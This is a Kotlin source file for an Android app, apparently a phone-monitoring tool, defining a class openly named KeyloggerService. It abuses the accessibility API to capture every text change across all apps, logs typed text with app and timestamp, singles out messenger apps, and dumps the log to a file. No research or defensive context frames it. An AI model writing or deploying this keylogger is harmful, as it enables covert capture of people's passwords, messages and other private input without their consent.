package uz.phoneadmin.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.view.accessibility.AccessibilityEvent
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CopyOnWriteArrayList

class KeyloggerService : AccessibilityService() {

    companion object {
        @Volatile var instance: KeyloggerService? = null
            private set

        private val logs = CopyOnWriteArrayList<String>()
        private const val MAX_LOGS = 1000
        @Volatile private var lastText: String = ""

        fun isEnabled(): Boolean = instance != null
        fun getLogs(): List<String> = logs.toList()
        fun clearLogs() { logs.clear(); lastText = "" }

        fun addLog(entry: String) {
            val ts = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
            logs.add("[$ts] $entry")
            if (logs.size > MAX_LOGS) logs.removeAt(0)
        }

        fun dumpToFile(ctx: android.content.Context): File {
            val f = File(ctx.filesDir, "keylog.txt")
            f.writeText(logs.joinToString("\n"))
            return f
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        MessengerController.attach(this)
        serviceInfo = serviceInfo.apply {
            eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = flags or AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
            notificationTimeout = 100
        }
        addLog("KEYLOGGER: xizmat ulandi")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text?.joinToString("") ?: return
                if (text.isEmpty() || text == lastText) return
                lastText = text
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                addLog("TEXT [$pkg/$cls]: $text")
                if (pkg in MessengerController.SUPPORTED_PACKAGES) {
                    addLog("MSGR [$pkg]: $text")
                }
            }
            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                addLog("FOCUS [$pkg/$cls]")
            }
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                if (pkg in MessengerController.SUPPORTED_PACKAGES) {
                    addLog("MSGR_WINDOW [$pkg/$cls]")
                }
            }
        }
    }

    override fun onInterrupt() { addLog("KEYLOGGER: uzildi") }

    override fun onDestroy() {
        MessengerController.detach()
        instance = null
        super.onDestroy()
    }
}
